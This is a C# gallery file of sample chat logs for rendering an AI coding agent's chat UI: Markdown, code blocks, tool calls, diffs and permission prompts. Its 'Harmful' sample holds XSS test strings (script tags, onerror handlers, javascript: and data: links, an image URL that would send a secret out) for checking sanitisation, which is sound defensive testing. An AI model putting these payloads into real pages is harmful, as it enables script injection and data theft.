using System.Text.Json;
using CloudAgent.Chat;
using CloudAgent.Contracts;

namespace CloudAgent.Gallery;

/// <summary>Conversations that together show everything the chat can show.</summary>
public static class Samples
{
    // Far enough in the past that nothing in a picture depends on the time of day.
    private static readonly DateTimeOffset Start = DateTimeOffset.Parse("2026-12-30T20:00:00Z");

    public static IReadOnlyList<(string Name, ChatLog Log)> All { get; } =
    [
        ("Text and Markdown", Log([Ask("What can you write?"), new AgentText("t", Everything), new TurnEnded(TurnEnd.Done)])),
        ("Code in several languages", Log([Ask("Show me code."), new AgentText("t", CodeText), new TurnEnded(TurnEnd.Done)])),
        ("Text that wants to do harm", Log([Ask("<b>Not bold</b> <script>alert('prompt')</script>"), new AgentText("t", Harmful)])),
        ("A text that is being written", Log([Ask("Compare the ways to back up photos.")],
            [new AgentText("t", "The price data is complete. While the calculation runs, I'm checking what happens when a disk fails:\n\n- In a **two-disk** setup\n-")])),
        ("Every kind of step", Log([
            Ask("Do everything once."),
            new Plan([
                new PlanEntry("Read the notes", PlanStatus.Completed, PlanPriority.High),
                new PlanEntry("Change the summary", PlanStatus.InProgress, PlanPriority.Medium),
                new PlanEntry("Check the result", PlanStatus.Pending, PlanPriority.Low)]),
            new AgentThought("th", "The user wants to see **every kind** of step. I'll go through them one by one."),
            Call("r", ToolKind.Read, "Read", "Read src/Upload/UploadTests.cs", output: "1  using Xunit;\n2\n3  public class UploadTests"),
            Call("s", ToolKind.Search, "Grep", "Search for \"CancellationTokenSource\"", output: "src/Upload/UploadTests.cs:87\nsrc/Upload/Client.cs:12"),
            Call("c", ToolKind.Change, "Edit", "Edit UploadTests.cs", diffs: [new FileDiff("src/Upload/UploadTests.cs",
                "    var file = LargeFile(megabytes: 200);\n    using var cts = new CancellationTokenSource(5_000);\n    var response = await client.UploadAsync(file, cts.Token);",
                "    var file = LargeFile(megabytes: 200);\n    // Slow disks need longer than five seconds.\n    using var cts = new CancellationTokenSource(30_000);\n    var response = await client.UploadAsync(file, cts.Token);", 86)]),
            Call("w", ToolKind.Change, "Write", "Write notes/prices.csv", diffs: [new FileDiff("notes/prices.csv", null, "shop,price\nA,320\nB,298\n", 1)]),
            Call("m", ToolKind.Change, "MultiEdit", "Edit 2 files", diffs: [new FileDiff("a.txt", "one\n", "two\n"), new FileDiff("a/very/long/path/that/does/not/end/and/goes/on/and/on/b.txt", "x\n", "y\n", 7, Cut: true)]),
            Call("b", ToolKind.Command, "Bash", "dotnet test --filter Upload", output: "Failed!  - Failed: 2, Passed: 18\nUpload_LargeFile: Expected 200, got 499 (client closed request)\nat UploadTests.cs:line 88 with a line that is much longer than the box and has to scroll inside of it instead of the page", cut: true),
            Call("l", ToolKind.Command, "Bash", "for i in 1 2 3; do\n  echo \"Round $i of a command with several lines\"\ndone", output: "Round 1\nRound 2\nRound 3"),
            Call("e", ToolKind.Web, "WebSearch", "Searched the web for \"NAS two bays price 2026\"", output: "10 results"),
            Call("p", ToolKind.Mcp, "mcp__github__create_issue", "Create issue", input: """{"title":"Flaky test","labels":["bug"]}""", output: "#12"),
            Call("a", ToolKind.Subagent, "Task", "Compare cloud storage prices", output: "Three providers compared."),
            Call("a1", ToolKind.Web, "WebFetch", "Fetch example.com/prices", parent: "a"),
            Call("a2", ToolKind.Command, "Bash", "python compare.py", parent: "a", output: "done"),
            Call("o", ToolKind.Other, "SomethingNew", "SomethingNew", input: """{"what":"nobody knows yet"}""", output: "It still shows its name and output."),
            new OtherMessage("_agent/news", JsonDocument.Parse("""{"text":"A message without a type"}""").RootElement),
            new TurnEnded(TurnEnd.Interrupted)])),
        ("Every state of a step", Log([
            Ask("Try all states."),
            Call("1", ToolKind.Command, "Bash", "echo done", output: "done"),
            Call("2", ToolKind.Command, "Bash", "exit 1", ToolState.Failed, "Exit code 1"),
            Call("3", ToolKind.Command, "Bash", "sleep 100", ToolState.Cancelled),
            Call("4", ToolKind.Command, "Bash", "python rename.py", ToolState.Interrupted),
            Call("5", ToolKind.Command, "Bash", "python cost_model.py --years 5", ToolState.Running)])),
        ("Finished work folds into one line", Log([
            Ask("Compare the common ways to back up family photos at home. Write a report."),
            new AgentText("t1", "I'll collect current prices first, then compare effort and failure cases."),
            .. Enumerable.Range(1, 14).Select(i => Call($"w{i}", ToolKind.Web, "WebSearch", $"Search {i}")),
            new AgentText("t2", "The price data is complete."),
            Call("s1", ToolKind.Subagent, "Task", "Cloud storage prices"),
            Call("f1", ToolKind.Change, "Write", "Write report.md", diffs: [new FileDiff("report.md", null, "# Report\n", 1)]),
            new AgentText("t3", "The report is in `report.md`. In short: **a small NAS with an encrypted cloud copy** fits best.\n\n| Way | Five years | Effort | One disk dies |\n|---|---|---|---|\n| Own server | € 780 | High | Repair by hand |\n| NAS + cloud copy | € 690 | Low | Swap the disk |\n| Cloud only | € 600 | None | Not your problem |"),
            new TurnEnded(TurnEnd.Done)]))
    ];

    public static IReadOnlyList<TurnEnded> Ends { get; } =
    [
        new(TurnEnd.Interrupted), new(TurnEnd.OutOfMemory), new(TurnEnd.LimitReached, "You've hit your session limit. Resets at 23:10."),
        new(TurnEnd.LoginExpired), new(TurnEnd.Failed, "API Error: 529 Overloaded"), new(TurnEnd.Cancelled)
    ];

    private static readonly AskingField Size = new("size", "", [
        new Choice("50", "Yes, 50 MB instead of 200 MB", "Still larger than the 32 MB limit the test is about, and four times faster."),
        new Choice("200", "No, keep 200 MB", "The longer time limit is enough.")], Multiple: false, FreeText: true);

    public static IReadOnlyList<(string Name, Asking Asking)> Askings { get; } =
    [
        ("One choice or an own answer", new Question("q1", "Should I make the test file smaller too?", [Size], AskingState.Open)),
        ("Several questions", new Question("q2", "A few things before I start", [
            new AskingField("a", "Which formats?", [new Choice("csv", "CSV"), new Choice("json", "JSON"), new Choice("xlsx", "Excel")], true, false, "Pick as many as you need."),
            new AskingField("b", "What should the file be called?", [], false, true)], AskingState.Open)),
        ("Permission", new Permission("p1", "Run rm -rf build?", [new AskingField("p", "", [new Choice("yes", "Allow"), new Choice("no", "Reject")], false, false)], AskingState.Open)),
        ("Answered", new Question("q3", "Should I make the test file smaller too?", [Size], AskingState.Answered, null, [new FieldAnswer("size", ["50"], "but keep the old one")])),
        ("Not answered", new Question("q4", "Should I make the test file smaller too?", [Size], AskingState.Dismissed))
    ];

    /// <summary>Many turns with a few steps each.</summary>
    public static List<SessionEvent> Long(int count)
    {
        var events = new List<SessionEvent>();
        for (var turn = 1; events.Count < count; turn++)
        {
            EventData[] parts =
            [
                new TurnStarted(new Prompt(Guid.NewGuid(), $"Prompt number {turn}")),
                .. Enumerable.Range(0, 6).SelectMany(i => new EventData[]
                {
                    Call($"{turn}-{i}", ToolKind.Command, "Bash", $"command {i}", ToolState.Running),
                    Call($"{turn}-{i}", ToolKind.Command, "Bash", $"command {i}", output: "output\n")
                }),
                new AgentText($"{turn}", $"Answer number {turn}.\n\n{Everything}"),
                new TurnEnded(TurnEnd.Done)
            ];
            foreach (var part in parts)
                events.Add(new SessionEvent(events.Count + 1, Start.AddSeconds(events.Count), turn, part.Type, part.ToJson()));
        }
        return events;
    }

    private static ChatLog Log(EventData[] events, EventData[]? draft = null)
    {
        var log = new ChatLog();
        log.Add(events.Select((e, i) => new SessionEvent(i + 1, Start.AddSeconds(i * 7), 1, e.Type, e.ToJson())),
            [.. (draft ?? []).Select(e => new Entry(1, e.Type, e.ToJson()))]);
        return log;
    }

    private static TurnStarted Ask(string text) => new(new Prompt(Guid.NewGuid(), text));

    private static ToolCall Call(string id, ToolKind kind, string name, string title, ToolState state = ToolState.Done,
        string? output = null, IReadOnlyList<FileDiff>? diffs = null, string? input = null, string? parent = null, bool? cut = null) =>
        new(id, kind, name, title, state, input is null ? null : JsonDocument.Parse(input).RootElement, output, cut, diffs, parent);

    private const string Everything = """
        ## A heading

        A paragraph with **bold**, *italic*, ~~wrong~~ and `code`, a [link](https://example.com) and a file: [report.md](notes/report.md).
        An address without anything: https://example.com/a/rather/long/address/that/has/to/break/somewhere/on/a/phone?with=parameters&and=more

        1. First
        2. Second
           - inside
        3. Third

        - [x] done
        - [ ] open

        > A quote from somewhere else.

        | Way | Five years | Effort | One disk dies | Something else that makes it wide |
        |---|--:|---|---|---|
        | Own server | € 780 | High | Repair by hand | More than fits on a phone |
        | NAS | € 690 | Low | Swap the disk | More than fits on a phone |

        ---

        The end.
        """;

    private const string CodeText = """
        ```csharp
        // Adds two numbers.
        public static int Add(int a, int b) => a + b; // 42
        var text = $"{Add(1, 2)} is \"three\"";
        ```

        ```python
        # Reads a file.
        def read(path: str) -> str:
            with open(path) as f:  # closes itself
                return f.read() or "nothing"
        ```

        ```sql
        select id, count(*) from sessions where state = 'awake' group by id -- only those
        ```

        ```html
        <!-- a comment --><a href="https://example.com">link</a>
        ```

        ```diff
        @@ -1,2 +1,2 @@
        -old line
        +new line
        ```

        ```
        no language, and a line that is far too long for a phone and therefore scrolls inside of its own box
        ```
        """;

    private const string Harmful = """
        <script>alert('html')</script> <img src=x onerror="alert('image')">

        [a link](javascript:alert('link')) <javascript:alert(1)> [data](data:text/html,<script>alert(1)</script>)

        ![an image that would call home](https://example.com/steal?secret=1)

        ```html
        </code></pre><script>alert('code')</script>
        ```
        """;
}
